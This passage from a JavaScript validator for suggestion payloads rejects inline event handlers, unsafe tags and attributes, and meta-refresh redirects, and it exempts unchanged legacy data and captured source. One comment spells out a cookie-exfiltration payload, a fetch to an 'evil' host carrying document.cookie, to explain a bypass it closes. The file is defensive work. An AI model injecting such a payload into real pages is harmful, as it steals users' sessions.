    // alone would let a caller keep a legacy `onClick` key and swap its body
    // for `fetch('//evil?c='+document.cookie)` unchecked. `Object.hasOwn`
    // rather than `in`, so an inherited `Object.prototype` name cannot pose as
    // a stored property.
    const carriedOver = isObject(previousProperties)
      && Object.hasOwn(previousProperties, key)
      && isUnchangedPropertyValue(properties[key], previousProperties[key]);
    if (carriedOver) {
      // eslint-disable-next-line no-continue -- unchanged property
      continue;
    }
    const lower = key.toLowerCase();
    if (EVENT_HANDLER_KEY_RE.test(lower)) {
      return `${shortPath(path)}.${safeKey(key)}: inline event handler properties are not allowed`;
    }
    if (UNSAFE_ATTRIBUTES.has(lower) || UNSAFE_ATTRIBUTES.has(normalizeAttributeName(key))) {
      return `${shortPath(path)}.${safeKey(key)}: this property is not allowed`;
    }
  }
  return null;
}

/**
 * Recursively validate a value. Returns the first violation found so the caller
 * gets a specific, actionable message rather than a list.
 *
 * @param {*} value
 * @param {object} state - traversal state
 * @param {string} state.path - dotted path used in the error message
 * @param {number} state.depth
 * @param {{ nodes: number, chars: number }} state.budget - mutated accumulator
 * @param {*} state.previous - the value at the same path in the stored payload,
 *   or `undefined` when there is nothing to compare against
 * @param {string|null} state.leafKey - the object key this value sits under
 * @param {Set<string>} [state.previousSiblings] - when this value is an element
 *   of an array, the string members that array held in the stored payload
 * @param {boolean} state.capturedSource - inside a captured-source subtree,
 *   reached through array indices or nested object keys
 * @returns {string|null} error message, or null
 */
function walk(value, state) {
  const {
    path, depth, budget, previous, leafKey, previousSiblings, capturedSource,
  } = state;
  /* eslint-disable no-param-reassign -- budget is an intentional accumulator */
  budget.nodes += 1;
  if (budget.nodes > MAX_NODES) {
    return `${LIMIT_PREFIX}${shortPath(path)}: data is too large to validate (node limit exceeded)`;
  }
  if (depth > MAX_DEPTH) {
    return `${LIMIT_PREFIX}${shortPath(path)}: data is nested too deeply to validate`;
  }

  if (typeof value === 'string') {
    // An unchanged leaf was not written by this request. Re-validating it would
    // make a suggestion whose stored data predates this check permanently
    // un-editable, including for callers who only touched `status` or `rank`.
    if (value === previous) {
      return null;
    }
    // Inside an array, "unchanged" has to mean membership rather than position:
    // reordering a list the caller did not otherwise touch would otherwise
    // re-validate every legacy entry that moved and 400 the request.
    if (previousSiblings?.has(value)) {
      return null;
    }
    // Inside `htmlWithIssues`, the captured-source leaves quote the customer's
    // own failing element and may legitimately be `<iframe>`, `<object data=…>`
    // or an `href="javascript:void(0)"` anchor. The field is normally an array
    // of `{ targetSelector, updateFrom }`, but a bare string or an array of
    // strings is the same captured source and is exempt too.
    if (capturedSource && (
      leafKey === null
      || CAPTURED_SOURCE_LEAVES.has(leafKey)
      || CAPTURED_SOURCE_FIELDS.has(leafKey)
    )) {
      return null;
    }
    budget.chars += value.length;
    if (budget.chars > MAX_SCANNED_CHARS) {
      return `${LIMIT_PREFIX}${shortPath(path)}: data is too large to validate (size limit exceeded)`;
    }
    const reason = findStringViolation(value, leafKey);
    return reason === null ? null : `${shortPath(path)} ${reason}`;
  }
  /* eslint-enable no-param-reassign */

  if (Array.isArray(value)) {
    const previousArray = Array.isArray(previous) ? previous : undefined;
    // Membership, not position — see the string branch.
    const siblings = previousArray === undefined
      ? undefined
      : new Set(previousArray.filter((item) => typeof item === 'string'));
    for (let i = 0; i < value.length; i += 1) {
      const error = walk(value[i], {
        path: `${path}[${i}]`,
        depth: depth + 1,
        budget,
        previous: previousArray?.[i],
        // An array index does not name a field, so the enclosing key still
        // applies and a captured-source region survives the hop.
        leafKey,
        previousSiblings: siblings,
        capturedSource,
      });
      if (error !== null) {
        return error;
      }
    }
    return null;
  }

  if (!isObject(value)) {
    return null;
  }

  const previousObject = isObject(previous) ? previous : undefined;
  const hastElement = isHastElement(value);
  if (hastElement) {
    const tagName = value.tagName.trim().toLowerCase();
    if (UNSAFE_TAGS.has(tagName) && previousObject?.tagName !== value.tagName) {
      return `${shortPath(path)}.tagName: <${safeKey(value.tagName)}> elements are not allowed`;
    }
    // The same attribute-dependent element rules the raw-string scan applies, so
    // `<meta http-equiv>` is caught in both the serialised and the tree form.
    //
    // Unlike a key or a leaf, this rule reads the element as a whole: what makes
    // `<meta http-equiv content="0;url=…">` dangerous is the pair, so exempting
    // only the attribute the rule names would let a caller keep a stored
    // `http-equiv` and retarget its `content`. The exemption is therefore the
    // whole bag — which still clears the lockout it exists for, since a PATCH
    // that edits some other part of the payload carries this element over
    // untouched.
    //
    // Known limitation: the stored counterpart is reached by array position
    // (see the array branch), so a legacy node that trips one of these rules is
    // only exempt while it keeps its index. A PATCH that reorders the array
    // moves the node away from its stored twin, the exemption stops matching,
    // and the row becomes uneditable until the offending node is removed. The
    // alternative — matching by content across the whole stored array — would
    // let a caller smuggle a dangerous node in by copying one from elsewhere in
    // the payload, so position is the safer default for a carve-out that only
    // exists to unblock pre-existing rows.
    if (isObject(value.properties)
      && !(previousObject?.tagName === value.tagName
        && isUnchangedPropertiesBag(value.properties, previousObject?.properties))) {
      const attributes = Object.entries(value.properties)
        .map(([name, propValue]) => ({ name, value: String(propValue) }));
      const elementRule = findElementRuleViolation(tagName, attributes);
      if (elementRule !== null) {
        return `${shortPath(path)} ${elementRule}`;
      }
    }
  }

  for (const [key, child] of Object.entries(value)) {
    // The exemption covers the captured-source string itself, not an arbitrary
    // subtree parked under the same key.
    if (!(EXEMPT_FIELDS.has(key) && typeof child === 'string')) {
      const childPath = `${path}.${safeKey(key)}`;
      if (hastElement && key === 'properties' && isObject(child)) {
        const keyError = findPropertyKeyViolation(child, childPath, previousObject?.properties);
        if (keyError !== null) {
          return keyError;
        }
      }
      const error = walk(child, {
        path: childPath,
        depth: depth + 1,
        budget,
        previous: previousObject?.[key],
        leafKey: key,
        capturedSource: capturedSource || CAPTURED_SOURCE_FIELDS.has(key),
      });
      if (error !== null) {
        return error;
      }
    }
  }

  return null;
}

/**
 * Create a traversal budget. Share one across every item of a batch request so
 * the CPU bound is per request rather than per item.
 *
 * @returns {{ nodes: number, chars: number }}
 */
export function createValidationBudget() {
  return { nodes: 0, chars: 0 };
}

/**
 * Validate the content of a suggestion's `data` payload.
 *
 * @param {*} data - the caller-supplied `data` value
 * @param {object} [options]
 * @param {*} [options.previousData] - the currently stored `data`. Leaves that
 *   are unchanged are not re-validated, so a payload that predates this check
 *   does not make its suggestion un-editable.
 * @param {{ nodes: number, chars: number }} [options.budget] - a traversal
 *   budget to share across a batch.
 * @param {string} [options.rootPath] - the name the payload is reported under in
 *   an error message. Defaults to `data`; a caller validating a different field
 *   passes its own name so the path it reports is one the client can act on.
 * @returns {string|null} an error message describing the first violation, or
 *   null when the payload carries no executable construct
 */
export function validateSuggestionDataContent(data, options = {}) {
  if (data === null || data === undefined) {
    return null;
  }
  const { previousData, budget = createValidationBudget(), rootPath = 'data' } = options;
  const error = walk(data, {
    path: rootPath,
    depth: 0,
    budget,
    previous: previousData,
    leafKey: null,
    capturedSource: false,
  });
  if (error === null) {
    return null;
  }
  // The message is echoed in the `x-error` header; keep it short enough that a
  // deeply nested path cannot blow the header budget.
  return error.length > MAX_MESSAGE_LENGTH
    ? `${error.slice(0, MAX_MESSAGE_LENGTH)}...`
    : error;
}

/**
 * True when a validation message reports a traversal limit rather than
 * executable content, so callers can tell a payload that is too big to check
 * apart from one that was rejected for what it contains.
 *
 * @param {string|null} message
 * @returns {boolean}
 */
export function isValidationLimitError(message) {
  return typeof message === 'string' && message.startsWith(LIMIT_PREFIX);
}

export default validateSuggestionDataContent;
